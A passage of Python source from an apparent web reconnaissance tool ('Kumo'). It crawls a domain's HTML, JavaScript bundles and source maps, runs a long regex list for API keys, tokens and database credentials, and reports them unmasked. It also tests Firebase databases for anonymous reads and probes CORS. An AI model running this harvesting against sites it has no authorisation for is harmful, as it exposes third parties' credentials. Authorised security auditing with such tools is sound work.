    if len(set(v)) <= 3:
        return False

    # Connection strings / URLs are meaningful as-is
    if "://" in v:
        return True

    entropy = entropy_of(v)
    # Generic catches (API Key, Secret Key, Auth Token, Twilio SID…) must look
    # genuinely random to survive.
    if entropy < 3.2:
        return False
    # pure lowercase hex of exactly 32 chars is usually an asset/build hash
    if len(v) == 32 and all(c in "0123456789abcdef" for c in low):
        return False
    return True


def scan_js_secrets(domain):
    """
    Scans JS files linked from the homepage for hardcoded secrets.
    Fetches each file IN MEMORY (no download), scans with 40+ regex patterns.
    Shows secrets in clear text — no masking.
    Skips third-party CDNs automatically.
    """
    import re as _re
    import urllib.parse as _up
    import threading as _thr

    SECRET_PATTERNS = [
        # ── AWS ──────────────────────────────────────────────────────
        (_re.compile(r'AKIA[0-9A-Z]{16}'),                                                                      "AWS Access Key ID",      "critical"),
        (_re.compile(r'(?i)(aws.?secret.?access.?key|aws_secret)\s*[:=]\s*["\']?([A-Za-z0-9/+=]{40})["\']?'),  "AWS Secret Key",          "critical"),
        (_re.compile(r'(?i)aws.?session.?token\s*[:=]\s*["\']([A-Za-z0-9/+=]{100,})["\']'),                    "AWS Session Token",       "critical"),
        (_re.compile(r'(?i)aws.?account.?id\s*[:=]\s*["\']?(\d{12})["\']?'),                                   "AWS Account ID",          "high"),
        # ── Google ───────────────────────────────────────────────────
        # Google browser keys (Maps, Firebase web config) are public by design;
        # only a key that works on a paid API matters, which needs a manual check.
        (_re.compile(r'AIza[0-9A-Za-z\-_]{35}'),                                                                "Google API Key",          "info"),
        (_re.compile(r'(?i)google.?client.?secret\s*[:=]\s*["\']([^"\']{20,})["\']'),                          "Google Client Secret",    "high"),
        (_re.compile(r'(?i)google.?oauth.?token\s*[:=]\s*["\']([^"\']{20,})["\']'),                            "Google OAuth Token",      "high"),
        (_re.compile(r'ya29\.[0-9A-Za-z\-_]+'),                                                                 "Google OAuth Token",      "high"),
        # ── GitHub ───────────────────────────────────────────────────
        (_re.compile(r'ghp_[A-Za-z0-9]{36}'),                                                                   "GitHub Personal Token",   "critical"),
        (_re.compile(r'gho_[A-Za-z0-9]{36}'),                                                                   "GitHub OAuth Token",      "critical"),
        (_re.compile(r'ghs_[A-Za-z0-9]{36}'),                                                                   "GitHub App Token",        "critical"),
        (_re.compile(r'(?i)github.?token\s*[:=]\s*["\']([A-Za-z0-9_\-]{20,})["\']'),                          "GitHub Token",            "critical"),
        # ── Stripe ───────────────────────────────────────────────────
        (_re.compile(r'sk_live_[0-9a-zA-Z]{24,}'),                                                              "Stripe Live Secret Key",  "critical"),
        (_re.compile(r'sk_test_[0-9a-zA-Z]{24,}'),                                                              "Stripe Test Secret Key",  "high"),
        (_re.compile(r'rk_live_[0-9a-zA-Z]{24,}'),                                                              "Stripe Restricted Key",   "critical"),
        # ── Slack ────────────────────────────────────────────────────
        (_re.compile(r'xox[baprs]-[0-9a-zA-Z\-]{10,}'),                                                        "Slack Token",             "high"),
        (_re.compile(r'https://hooks\.slack\.com/services/[A-Za-z0-9/]+'),                                      "Slack Webhook",           "high"),
        # ── Twilio ───────────────────────────────────────────────────
        (_re.compile(r'AC[a-z0-9]{32}'),                                                                        "Twilio Account SID",      "high"),
        (_re.compile(r'SK[0-9a-fA-F]{32}'),                                                                     "Twilio API Key",          "high"),
        # ── SendGrid ─────────────────────────────────────────────────
        (_re.compile(r'SG\.[A-Za-z0-9\-_]{22}\.[A-Za-z0-9\-_]{43}'),                                         "SendGrid API Key",        "high"),
        # ── Mailgun / Mailchimp ───────────────────────────────────────
        (_re.compile(r'key-[0-9a-zA-Z]{32}'),                                                                   "Mailgun API Key",         "high"),
        (_re.compile(r'(?i)mailchimp.?api.?key\s*[:=]\s*["\']([a-zA-Z0-9\-]{36})["\']'),                      "Mailchimp API Key",       "high"),
        # ── Firebase ─────────────────────────────────────────────────
        (_re.compile(r'(?i)(firebase.?api.?key|firebase.?key)\s*[:=]\s*["\']([A-Za-z0-9\-_]{30,})["\']'),     "Firebase API Key",        "info"),
        (_re.compile(r'https://[a-zA-Z0-9\-]+\.firebaseio\.com'),                                               "Firebase Database URL",   "medium"),
        # ── JWT ──────────────────────────────────────────────────────
        (_re.compile(r'eyJ[A-Za-z0-9\-_=]+\.[A-Za-z0-9\-_=]+\.?[A-Za-z0-9\-_=]*'),                           "JWT Token",               "high"),
        (_re.compile(r'(?i)(jwt.?secret|jwt.?key|token.?secret)\s*[:=]\s*["\']([^"\']{16,})["\']'),            "JWT Secret",              "critical"),
        # ── Database URLs ────────────────────────────────────────────
        (_re.compile(r'(?i)mongodb(\+srv)?://[^\s"\'<>]{8,}'),                                                  "MongoDB URL",             "critical"),
        (_re.compile(r'(?i)postgres(ql)?://[^\s"\'<>]{8,}'),                                                    "PostgreSQL URL",          "critical"),
        (_re.compile(r'(?i)mysql://[^\s"\'<>]{8,}'),                                                            "MySQL URL",               "critical"),
        (_re.compile(r'(?i)redis://[^\s"\'<>]{8,}'),                                                            "Redis URL",               "high"),
        (_re.compile(r'(?i)amqp://[^\s"\'<>]{8,}'),                                                             "AMQP/RabbitMQ URL",       "high"),
        # ── Generic API Keys / Tokens ────────────────────────────────
        (_re.compile(r'(?i)(api[_\-]?key|apikey|api[_\-]?secret)\s*[:=]\s*["\']([A-Za-z0-9\-_]{16,64})["\']'), "API Key",               "high"),
        (_re.compile(r'(?i)(secret[_\-]?key|client[_\-]?secret)\s*[:=]\s*["\']([^"\']{16,})["\']'),           "Secret Key",              "high"),
        (_re.compile(r'(?i)(access[_\-]?token|auth[_\-]?token|bearer[_\-]?token)\s*[:=]\s*["\']([A-Za-z0-9\-_.]{20,})["\']'), "Auth Token", "high"),
        (_re.compile(r'(?i)(password|passwd|db_pass|db_password)\s*[:=]\s*["\']([^"\']{8,64})["\']'),          "Hardcoded Password",      "high"),
        # ── Private Keys ─────────────────────────────────────────────
        (_re.compile(r'-----BEGIN (RSA |EC |DSA |OPENSSH )?PRIVATE KEY-----'),                                  "Private Key",             "critical"),
        # ── Internal URLs ────────────────────────────────────────────
        (_re.compile(r'https?://(localhost|127\.0\.0\.1|10\.\d+\.\d+\.\d+|192\.168\.\d+\.\d+|172\.(1[6-9]|2\d|3[01])\.\d+\.\d+)[:\d/]\S+'), "Internal URL", "medium"),
        # ── Heroku / Netlify / Vercel ─────────────────────────────────
        (_re.compile(r'(?i)heroku.?api.?key\s*[:=]\s*["\']([0-9a-fA-F\-]{36})["\']'),                         "Heroku API Key",          "high"),
        (_re.compile(r'(?i)(netlify|vercel).?token\s*[:=]\s*["\']([A-Za-z0-9_\-]{20,})["\']'),                 "Netlify/Vercel Token",    "high"),
        # ── Shopify ───────────────────────────────────────────────────
        (_re.compile(r'shppa_[a-fA-F0-9]{32}'),                                                                 "Shopify Private App Key", "critical"),
        (_re.compile(r'shpss_[a-fA-F0-9]{32}'),                                                                 "Shopify Shared Secret",   "critical"),
        # ── AI / LLM providers ────────────────────────────────────────
        (_re.compile(r'sk-[A-Za-z0-9]{20}T3BlbkFJ[A-Za-z0-9]{20}'),                                             "OpenAI API Key",          "critical"),
        (_re.compile(r'sk-proj-[A-Za-z0-9_\-]{20,}'),                                                           "OpenAI Project Key",      "critical"),
        (_re.compile(r'sk-ant-api\d{2}-[A-Za-z0-9_\-]{20,}'),                                                   "Anthropic API Key",       "critical"),
        (_re.compile(r'(?i)hf_[A-Za-z0-9]{34}'),                                                                "HuggingFace Token",       "high"),
        # ── GitLab / Atlassian / npm / packages ───────────────────────
        (_re.compile(r'glpat-[A-Za-z0-9_\-]{20}'),                                                              "GitLab Personal Token",   "critical"),
        (_re.compile(r'npm_[A-Za-z0-9]{36}'),                                                                   "npm Access Token",        "critical"),
        (_re.compile(r'ATATT[A-Za-z0-9_\-=]{20,}'),                                                             "Atlassian API Token",     "critical"),
        (_re.compile(r'dop_v1_[a-f0-9]{64}'),                                                                   "DigitalOcean Token",      "critical"),
        (_re.compile(r'hvs\.[A-Za-z0-9_\-]{20,}'),                                                              "HashiCorp Vault Token",   "critical"),
        # ── Supabase / Algolia / Mapbox / Cloudinary / Airtable ───────
        (_re.compile(r'(?i)supabase[._\-]?(?:anon|service[._\-]?role)?[._\-]?key\s*[:=]\s*["\']([A-Za-z0-9._\-]{30,})["\']'), "Supabase Key", "high"),
        (_re.compile(r'(?i)algolia[._\-]?(?:admin|api)?[._\-]?key\s*[:=]\s*["\']([A-Za-z0-9]{32})["\']'),      "Algolia API Key",         "high"),
        (_re.compile(r'sk\.eyJ[A-Za-z0-9_\-]{20,}\.[A-Za-z0-9_\-]{20,}'),                                       "Mapbox Secret Token",     "critical"),
        (_re.compile(r'cloudinary://[0-9]{10,}:[A-Za-z0-9_\-]{20,}@[A-Za-z0-9_\-]+'),                           "Cloudinary URL",          "critical"),
        (_re.compile(r'(?i)airtable[._\-]?api[._\-]?key\s*[:=]\s*["\'](key[A-Za-z0-9]{14})["\']'),             "Airtable API Key",        "high"),
        (_re.compile(r'pat[A-Za-z0-9]{14}\.[a-f0-9]{64}'),                                                      "Airtable PAT",            "critical"),
        # ── Payments ──────────────────────────────────────────────────
        (_re.compile(r'sq0atp-[A-Za-z0-9_\-]{22}'),                                                             "Square Access Token",     "critical"),
        (_re.compile(r'sq0csp-[A-Za-z0-9_\-]{43}'),                                                             "Square OAuth Secret",     "critical"),
        (_re.compile(r'access_token\$production\$[a-z0-9]{16}\$[a-f0-9]{32}'),                                  "Braintree Token",         "critical"),
        # ── Messaging / bots ──────────────────────────────────────────
        (_re.compile(r'\d{9,10}:AA[A-Za-z0-9_\-]{33}'),                                                         "Telegram Bot Token",      "high"),
        (_re.compile(r'https://discord(?:app)?\.com/api/webhooks/\d+/[A-Za-z0-9_\-]+'),                         "Discord Webhook",         "high"),
        (_re.compile(r'(?i)twilio[._\-]?auth[._\-]?token\s*[:=]\s*["\']([a-f0-9]{32})["\']'),                  "Twilio Auth Token",       "critical"),
        # ── Monitoring / infra ────────────────────────────────────────
        (_re.compile(r'https://[a-f0-9]{32}@[a-z0-9.\-]*sentry\.io/\d+'),                                       "Sentry DSN (with key)",   "medium"),
        (_re.compile(r'(?i)datadog[._\-]?api[._\-]?key\s*[:=]\s*["\']([a-f0-9]{32})["\']'),                    "Datadog API Key",         "high"),
        (_re.compile(r'(?i)new[._\-]?relic[._\-]?(?:license|api)[._\-]?key\s*[:=]\s*["\']([A-Za-z0-9]{40})["\']'), "New Relic Key",       "high"),
        # ── Azure / cloud storage ─────────────────────────────────────
        (_re.compile(r'DefaultEndpointsProtocol=https;AccountName=[A-Za-z0-9]+;AccountKey=[A-Za-z0-9+/=]{80,}'), "Azure Storage Key",      "critical"),
        (_re.compile(r'(?i)"type"\s*:\s*"service_account"'),                                                    "GCP Service Account JSON","critical"),
        (_re.compile(r'(?i)sas[._\-]?token\s*[:=]\s*["\'](sv=[^"\']{20,})["\']'),                              "Azure SAS Token",         "high"),
        # ── Basic auth in URLs ────────────────────────────────────────
        (_re.compile(r'https?://[A-Za-z0-9._%\-]{2,40}:[^\s"\'@/]{4,40}@[A-Za-z0-9.\-]{3,}'),                   "Credentials in URL",      "critical"),
    ]

    SKIP_CDNS = [
        "jquery", "bootstrap", "google-analytics", "googletagmanager",
        "facebook.net", "twitter", "cdn.jsdelivr", "cdnjs.cloudflare",
        "unpkg.com", "ajax.googleapis", "hotjar", "intercom",
        "segment.io", "mixpanel", "recaptcha", "cloudflare.com/ajax",
        "newrelic", "datadog", "sentry-cdn", "bugsnag",
    ]

    result = {"domain": domain, "js_files": [], "secrets": [], "total": 0,
              "sources": {"inline_scripts": 0, "js_files": 0, "html": 0, "chunks": 0}}

    UA = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"}
    MAX_FILES = 60

    # The site's own brand token, e.g. "github" for github.com — asset hosts such
    # as github.githubassets.com or static.shop-cdn.net belong to the target even
    # though the netloc is not the domain itself. Only skipping the *known*
    # third-party CDNs (rather than requiring an exact domain match) is what lets
    # us actually reach a modern site's real application bundles.
    brand = domain.split(".")[0].lower()

    def is_first_party(netloc):
        if not netloc:
            return True
        nl = netloc.lower()
        if any(c in nl for c in SKIP_CDNS):
            return False
        if domain in nl or nl.endswith("." + domain):
            return True
        if len(brand) >= 4 and brand in nl:
            return True          # github.githubassets.com, corp-cdn.net, …
        if any(nl.startswith(p) for p in ("assets.", "static.", "cdn.", "js.", "media.")):
            return True
        return False

    def absolutise(url, scheme, base_netloc=None):
        url = url.strip()
        if url.startswith("//"):
            return "https:" + url
        if url.startswith(("http://", "https://")):
            return url
        if url.startswith("/"):
            return f"{scheme}://{base_netloc or domain}{url}"
        return f"{scheme}://{base_netloc or domain}/" + url.lstrip("./")

    sources = []          # (label, text) pairs that get scanned
    js_urls = set()

    # ── Step 1: homepage — scan the HTML itself, every inline script, and
    #    collect JS from <script src>, <link rel=preload/modulepreload>, and
    #    plain "....js" strings in the markup. ─────────────────────────────
    html, used_scheme = None, "https"
    for scheme in ["https", "http"]:
        try:
            resp = requests.get(f"{scheme}://{domain}", timeout=9, verify=False,
                                allow_redirects=True, headers=UA)
            if resp.status_code == 200 and resp.text:
                html, used_scheme = resp.text, scheme
                break
        except Exception:
            continue

    if html:
        sources.append(("(homepage HTML)", html[:800_000]))
        result["sources"]["html"] = 1

        # inline <script> blocks — a very common home for config objects
        for m in _re.finditer(r'(?is)<script(?![^>]*\bsrc=)[^>]*>(.*?)</script>', html):
            blk = m.group(1)
            if blk and blk.strip():
                result["sources"]["inline_scripts"] += 1
                sources.append((f"(inline script #{result['sources']['inline_scripts']})",
                                blk[:400_000]))

        # <script src>, preloaded modules, and any bare .js reference
        patterns = [
            r'<script[^>]+src=["\']([^"\'> ]+)["\']',
            r'<link[^>]+(?:rel=["\'](?:modulepreload|preload)["\'][^>]*)href=["\']([^"\']+\.m?js[^"\']*)["\']',
            r'<link[^>]+href=["\']([^"\']+\.m?js[^"\']*)["\'][^>]*rel=["\'](?:modulepreload|preload)["\']',
            r'["\'](/[^"\'<>\s]+\.m?js(?:\?[^"\'<>\s]{0,60})?)["\']',
        ]
        for pat in patterns:
            for m in _re.finditer(pat, html, _re.I):
                raw = m.group(1).strip()
                if not raw or any(c in raw.lower() for c in SKIP_CDNS):
                    continue
                u = absolutise(raw, used_scheme)
                if is_first_party(_up.urlparse(u).netloc):
                    js_urls.add(u)

    if not js_urls and not sources:
        result["error"] = "Homepage unreachable — nothing to scan"
        return result

    # ── Step 1b: a few more first-party pages. Login and app pages often load
    #    bundles the marketing homepage never does. ──────────────────────────
    if html:
        extra_pages = []
        for m in _re.finditer(r'href=["\'](/[A-Za-z0-9_\-/]{1,60})["\']', html):
            pth = m.group(1)
            if pth != "/" and not _re.search(r'\.(css|png|jpe?g|svg|ico|woff2?|pdf|xml)$', pth, _re.I) \
                    and pth not in extra_pages:
                extra_pages.append(pth)
        prio = [p for p in extra_pages if _re.search(r'login|signin|app|account|dashboard|portal|admin', p, _re.I)]
        extra_pages = (prio + [p for p in extra_pages if p not in prio])[:5]

        def _page_js(pth):
            try:
                pr = requests.get(f"{used_scheme}://{domain}{pth}", timeout=8, verify=False,
                                  allow_redirects=True, headers=UA)
            except Exception:
                return []
            if pr.status_code != 200 or not pr.text:
                return []
            out = []
            for m2 in _re.finditer(r'<script[^>]+src=["\']([^"\'> ]+)["\']', pr.text, _re.I):
                raw = m2.group(1).strip()
                if raw and not any(c in raw.lower() for c in SKIP_CDNS):
                    u2 = absolutise(raw, used_scheme)
                    if is_first_party(_up.urlparse(u2).netloc):
                        out.append(u2)
            return out
        if extra_pages:
            with concurrent.futures.ThreadPoolExecutor(max_workers=5) as ex:
                for lst in ex.map(_page_js, extra_pages):
                    js_urls.update(lst)
            result["sources"]["pages"] = len(extra_pages)

    # ── Step 2: fetch the JS files, then follow one level of webpack/Vite
    #    chunk references found inside them (that is where SPA secrets live). ──
    _lock = _thr.Lock()
    fetched = set()
    map_urls = set()

    def fetch_js(u, collect_chunks=False):
        if u in fetched or len(fetched) >= MAX_FILES:
            return []
        fetched.add(u)
        try:
            r = requests.get(u, timeout=9, verify=False, headers=UA)
            if r.status_code != 200 or not r.text:
                return []
            body = r.text[:800_000]
        except Exception:
            return []
        with _lock:
            sources.append((u.split("?")[0][-70:], body))
            result["js_files"].append(u)
            # A source map holds the original, unminified source (comments,
            # config, internal URLs). Queue it when the bundle points at one.
            sm = _re.search(r'//[#@]\s*sourceMappingURL=([^\s\'"]+\.map)\s*$', body[-600:], _re.M)
            if sm and not sm.group(1).startswith("data:"):
                map_urls.add(_up.urljoin(u, sm.group(1)))
        if not collect_chunks:
            return []
        # chunk manifests: "static/js/453.9f2a.chunk.js", "/assets/index-ab12.js"
        found = []
        base_netloc = _up.urlparse(u).netloc
        for m in _re.finditer(r'["\']([\w./\-]{3,120}?\.m?js)(?:\?[\w=&.\-]{0,40})?["\']', body):
            cand = m.group(1)
            if any(c in cand.lower() for c in SKIP_CDNS):
                continue
            if not any(k in cand for k in ("chunk", "static/js", "assets/", "/js/", "bundle", "main", "vendor", "app")):
                continue
            cu = absolutise(cand, used_scheme, base_netloc)
            if is_first_party(_up.urlparse(cu).netloc) and cu not in fetched:
                found.append(cu)
        return found[:40]

    primary = list(js_urls)[:MAX_FILES]
    chunk_lists = []
    if primary:
        with concurrent.futures.ThreadPoolExecutor(max_workers=10) as ex:
            chunk_lists = list(ex.map(lambda u: fetch_js(u, True), primary))

    chunks = []
    for lst in chunk_lists:
        for c in lst:
            if c not in fetched and c not in chunks:
                chunks.append(c)
    chunks = chunks[:max(0, MAX_FILES - len(fetched))]
    if chunks:
        with concurrent.futures.ThreadPoolExecutor(max_workers=10) as ex:
            list(ex.map(lambda u: fetch_js(u, False), chunks))
        result["sources"]["chunks"] = len(chunks)

    result["sources"]["js_files"] = len(result["js_files"])

    # ── Step 2b: source maps. Their sourcesContent is the original code. ──
    result["source_maps"] = []

    def fetch_map(mu):
        try:
            r = requests.get(mu, timeout=9, verify=False, headers=UA)
            if r.status_code != 200 or len(r.content) > 25_000_000:
                return None
            data = r.json()
        except Exception:
            return None
        if not isinstance(data, dict) or "mappings" not in data:
            return None
        files = [s for s in (data.get("sources") or []) if isinstance(s, str)]
        content = data.get("sourcesContent") or []
        joined = "\n".join(c for c in content if isinstance(c, str))[:3_000_000]
        return {"url": mu, "files": len(files),
                "original_paths": [f for f in files if "node_modules" not in f][:25],
                "has_source": bool(joined), "_text": joined}

    if map_urls:
        with concurrent.futures.ThreadPoolExecutor(max_workers=6) as ex:
            for m in ex.map(fetch_map, sorted(map_urls)[:15]):
                if not m:
                    continue
                if m["_text"]:
                    sources.append((f"(source map) {m['url'].split('/')[-1][:60]}", m.pop("_text")))
                else:
                    m.pop("_text", None)
                result["source_maps"].append(m)
        result["sources"]["source_maps"] = len(result["source_maps"])

    # ── Step 3: scan every collected source ─────────────────────────────────
    def scan_text(label, content):
        for pattern, secret_type, severity in SECRET_PATTERNS:
            for match in pattern.finditer(content):
                # Pick the most meaningful capture: the longest group, falling
                # back to the whole match. (Some patterns have small optional
                # groups such as "(\\+srv)" that must not be taken as the value.)
                value = match.group(0)
                try:
                    groups = [g for g in (match.groups() or ()) if g]
                    if groups:
                        longest = max(groups, key=len)
                        if len(longest) >= max(8, len(match.group(0)) // 3):
                            value = longest
                except Exception:
                    pass
                value = (value or "").strip()
                if not _plausible_secret(value, secret_type):
                    continue
                if secret_type == "Internal URL" and f"//{domain}" in value:
                    continue          # the site's own address (a target on a private IP)
                start = content.rfind('\n', 0, match.start()) + 1
                end = content.find('\n', match.end())
                line = content[start:end if end > 0 else start + 160].strip()[:160]
                with _lock:
                    result["secrets"].append({
                        "type": secret_type,
                        "severity": severity,
                        "value": value[:200],       # clear text, no masking
                        "file": label,
                        "line": line,
                    })

    for label, text in sources:
        try:
            scan_text(label, text)
        except Exception:
            pass

    # Deduplicate: one finding per (type + value) pair
    seen, unique = set(), []
    for s in result["secrets"]:
        key = (s["type"], s["value"][:40])
        if key not in seen:
            seen.add(key)
            unique.append(s)

    # ── Step 4: Firebase Realtime Databases the code talks to: are they open? ──
    fb_hosts = set()
    for _lbl, text in sources:
        for m in _re.finditer(r'https?://([a-z0-9\-]{3,80}(?:\.firebaseio\.com|-default-rtdb\.[a-z0-9\-]+\.firebasedatabase\.app))', text, _re.I):
            fb_hosts.add(m.group(1).lower())
    result["firebase"] = []
    if fb_hosts:
        with concurrent.futures.ThreadPoolExecutor(max_workers=5) as ex:
            for fb in ex.map(_firebase_rtdb_check, sorted(fb_hosts)[:10]):
                result["firebase"].append(fb)
                if fb["state"] == "open":
                    unique.append({"type": "Firebase Realtime DB readable without auth",
                                   "severity": "critical" if fb["keys"] else "medium",
                                   "value": fb["url"], "file": "(live check)",
                                   "line": ("top-level keys: " + ", ".join(fb["keys"][:12])) if fb["keys"]
                                           else "database answers anonymously but is empty"})

    if any(s["type"] in ("Google API Key", "Firebase API Key") for s in unique):
        result["note"] = ("Google and Firebase browser keys are public by design and shown as info. "
                          "One only matters if it works on a paid API it was not restricted from.")

    result["secrets"] = sorted(
        unique,
        key=lambda x: {"critical": 0, "high": 1, "medium": 2, "low": 3}.get(x["severity"], 4)
    )
    result["total"] = len(result["secrets"])
    return result


def _firebase_rtdb_check(host):
    """
    Is a Firebase Realtime Database readable anonymously?

    GET /.json?shallow=true is the standard check: it returns only the
    top-level keys (never the data under them), "Permission denied" when rules
    are locked, and an error when the database does not exist. Read-only:
    nothing is ever written.
    """
    out = {"host": host, "url": f"https://{host}/.json", "state": "unknown", "keys": []}
    if not HAS_REQUESTS:
        return out
    try:
        r = requests.get(f"https://{host}/.json?shallow=true", timeout=8,
                         headers={"User-Agent": DEFAULT_UA})
    except Exception:
        out["state"] = "unreachable"
        return out
    txt = (r.text or "")[:2000]
    if r.status_code in (401, 403) or "Permission denied" in txt:
        out["state"] = "locked"
    elif r.status_code == 404 or "Firebase error" in txt or "does not exist" in txt:
        out["state"] = "missing"
    elif r.status_code == 423 or "deactivated" in txt.lower():
        out["state"] = "deactivated"
    elif r.status_code == 200:
        try:
            data = r.json()
        except Exception:
            data = "x"
        if data is None or isinstance(data, dict):
            out["state"] = "open"
            out["keys"] = sorted(str(k) for k in (data or {}).keys())[:50]
    return out


# ═══════════════════════════════════════════════════════════════════
# MODULE: CONTENT INTELLIGENCE (JS/HTML URL & info extractor)
# ═══════════════════════════════════════════════════════════════════
def scan_http_inspect(domain):
    """
    HTTP Inspector — the DevTools "Network" tab, headless.

    Shows exactly what went out and what came back:
      • Full request headers Kumo sent
      • Full response headers, verbatim and in order
      • The complete redirect chain (each hop, status, Location, timing)
      • Cookies with their security flags (Secure / HttpOnly / SameSite)
      • Response timing, size, protocol, final URL, TLS details
      • Allowed HTTP methods (OPTIONS) and CORS behaviour
      • Notable/non-standard headers a defender should look at

    Detection/inspection only — plain GET/OPTIONS requests, no payloads.
    """
    if not HAS_REQUESTS:
        return {"error": "requests required"}

    import time as _t
    UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
          "(KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36")

    # Only advertise content encodings we can actually decode. Claiming "br"
    # without the brotli module means the server sends brotli-compressed bytes
    # that requests cannot inflate — the body then reads as binary garbage.
    _encodings = ["gzip", "deflate"]
    try:
        import brotli  # noqa: F401
        _encodings.append("br")
    except Exception:
        try:
            import brotlicffi  # noqa: F401
            _encodings.append("br")
        except Exception:
            pass
    try:
        import zstandard  # noqa: F401
        _encodings.append("zstd")
    except Exception:
        pass

    REQ_HEADERS = {
        "User-Agent": UA,
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9",
        "Accept-Encoding": ", ".join(_encodings),
        "Connection": "keep-alive",
        "Upgrade-Insecure-Requests": "1",
    }
    try:
        import urllib3
        urllib3.disable_warnings()
    except Exception:
        pass

    result = {
        "domain": domain, "request": {}, "response": {}, "redirect_chain": [],
        "cookies": [], "timing": {}, "methods": {}, "cors": {},
        "notable_headers": [], "security_headers": {}, "error": None,
    }

    resp = None
    scheme_used = None
    for scheme in ("https", "http"):
        try:
            t0 = _t.time()
            resp = requests.get(f"{scheme}://{domain}", headers=REQ_HEADERS,
                                timeout=12, verify=False, allow_redirects=True)
            result["timing"]["total_ms"] = round((_t.time() - t0) * 1000)
            scheme_used = scheme
            break
        except Exception as e:
            result["error"] = str(e)[:120]
            continue
    if resp is None:
        return {"error": result["error"] or "Host unreachable"}

    result["error"] = None

    # ── REQUEST (exactly what we sent, after requests' own additions) ──
    try:
        sent = resp.request
        result["request"] = {
            "method":     sent.method,
            "url":        sent.url,
            "http_line":  f"{sent.method} {sent.path_url} HTTP/1.1",
            "headers":    [{"name": k, "value": str(v)} for k, v in sent.headers.items()],
            "body":       (sent.body or "") if isinstance(sent.body, str) else "",
        }
    except Exception:
        result["request"] = {"headers": [{"name": k, "value": v} for k, v in REQ_HEADERS.items()]}

    # ── REDIRECT CHAIN (every hop, like DevTools) ──
    for hop in list(resp.history) + [resp]:
        try:
            result["redirect_chain"].append({
                "url":         hop.url,
                "status":      hop.status_code,
                "reason":      getattr(hop, "reason", ""),
                "location":    hop.headers.get("Location", ""),
                "size":        len(hop.content) if hop is resp else int(hop.headers.get("Content-Length") or 0),
                "elapsed_ms":  round(hop.elapsed.total_seconds() * 1000) if hop.elapsed else 0,
                "server":      hop.headers.get("Server", ""),
            })
        except Exception:
            pass

    # ── RESPONSE ──
    body_preview = ""
    try:
        ct = resp.headers.get("Content-Type", "").lower()
        enc_hdr = (resp.headers.get("Content-Encoding", "") or "").lower()
        # If the body arrived in an encoding we can't inflate, skip the preview
        # instead of printing undecodable bytes as mojibake.
        undecodable = any(e in enc_hdr for e in ("br", "zstd", "compress")) and \
            not any(e in enc_hdr for e in _encodings)
        if undecodable:
            body_preview = f"[body is {enc_hdr}-compressed — preview unavailable " \
                           f"(install the matching decoder to view it)]"
        elif any(t in ct for t in ("text", "json", "xml", "javascript", "html")):
            txt = (resp.text or "")[:1500]
            # Mojibake guard: real markup is mostly printable ASCII.
            printable = sum(1 for c in txt[:400] if 32 <= ord(c) < 127 or c in "\r\n\t")
            if txt and printable / max(1, len(txt[:400])) > 0.75:
                body_preview = txt
            else:
                body_preview = "[binary or undecodable content — preview suppressed]"
    except Exception:
        pass

    result["response"] = {
        "status":        resp.status_code,
        "reason":        getattr(resp, "reason", ""),
        "final_url":     resp.url,
        "scheme":        scheme_used,
        "size":          len(resp.content),
        "content_type":  resp.headers.get("Content-Type", ""),
        "server":        resp.headers.get("Server", ""),
        "headers":       [{"name": k, "value": str(v)} for k, v in resp.headers.items()],
        "header_count":  len(resp.headers),
        "body_preview":  body_preview,
        "elapsed_ms":    round(resp.elapsed.total_seconds() * 1000) if resp.elapsed else 0,
        "encoding":      resp.encoding or "",
    }

    # ── COOKIES + security flags ──
    for c in resp.cookies:
        issues = []
        if not c.secure:
            issues.append("no Secure flag")
        rest = getattr(c, "_rest", {}) or {}
        http_only = any(str(k).lower() == "httponly" for k in rest)
        if not http_only:
            issues.append("no HttpOnly (readable by JS)")
        samesite = next((str(v) for k, v in rest.items() if str(k).lower() == "samesite"), "")
        if not samesite:
            issues.append("no SameSite")
        result["cookies"].append({
            "name": c.name,
            "value": (c.value or "")[:60] + ("…" if c.value and len(c.value) > 60 else ""),
            "domain": c.domain, "path": c.path,
            "secure": bool(c.secure), "httponly": http_only,
            "samesite": samesite, "expires": c.expires or "session",
            "issues": issues,
            "severity": "medium" if len(issues) >= 2 else ("low" if issues else "info"),
        })

    # ── ALLOWED METHODS (OPTIONS) + CORS ──
    try:
        o = requests.options(f"{scheme_used}://{domain}", headers=REQ_HEADERS,
                             timeout=8, verify=False, allow_redirects=False)
        allow = o.headers.get("Allow") or o.headers.get("Access-Control-Allow-Methods") or ""
        methods = [m.strip().upper() for m in allow.split(",") if m.strip()]
        risky = [m for m in methods if m in ("PUT", "DELETE", "TRACE", "TRACK", "PATCH", "CONNECT")]
        result["methods"] = {"status": o.status_code, "allowed": methods, "risky": risky,
                             "raw": allow[:200]}
    except Exception:
        result["methods"] = {"status": None, "allowed": [], "risky": [], "raw": ""}

    try:
        probe_origin = "https://kumo-recon.example"
        c = requests.get(f"{scheme_used}://{domain}",
                         headers=dict(REQ_HEADERS, Origin=probe_origin),
                         timeout=8, verify=False, allow_redirects=False)
        acao = c.headers.get("Access-Control-Allow-Origin", "")
        acac = c.headers.get("Access-Control-Allow-Credentials", "")
        note, sev = "", "info"
        if acao == "*":
            note, sev = "Wildcard origin allowed", "low"
        elif acao and probe_origin in acao:
            note = "Reflects arbitrary Origin"
            sev = "high" if acac.lower() == "true" else "medium"
        result["cors"] = {"allow_origin": acao, "allow_credentials": acac,
                          "reflected": bool(acao and probe_origin in acao),
                          "note": note, "severity": sev}
    except Exception:
        result["cors"] = {}

    # ── SECURITY HEADERS present/absent (quick at-a-glance) ──
    SEC = ["Strict-Transport-Security", "Content-Security-Policy", "X-Frame-Options",
           "X-Content-Type-Options", "Referrer-Policy", "Permissions-Policy"]
    result["security_headers"] = {
        h: resp.headers.get(h, "") for h in SEC
    }

    # ── NOTABLE / NON-STANDARD HEADERS worth a look ──
    STANDARD = {
        "date", "content-type", "content-length", "connection", "server", "vary",
        "cache-control", "expires", "last-modified", "etag", "accept-ranges",
        "content-encoding", "transfer-encoding", "location", "set-cookie", "age",
        "strict-transport-security", "content-security-policy", "x-frame-options",
        "x-content-type-options", "referrer-policy", "permissions-policy", "pragma",
        "content-language", "alt-svc", "link", "report-to", "nel",
    }
    LEAKY = {
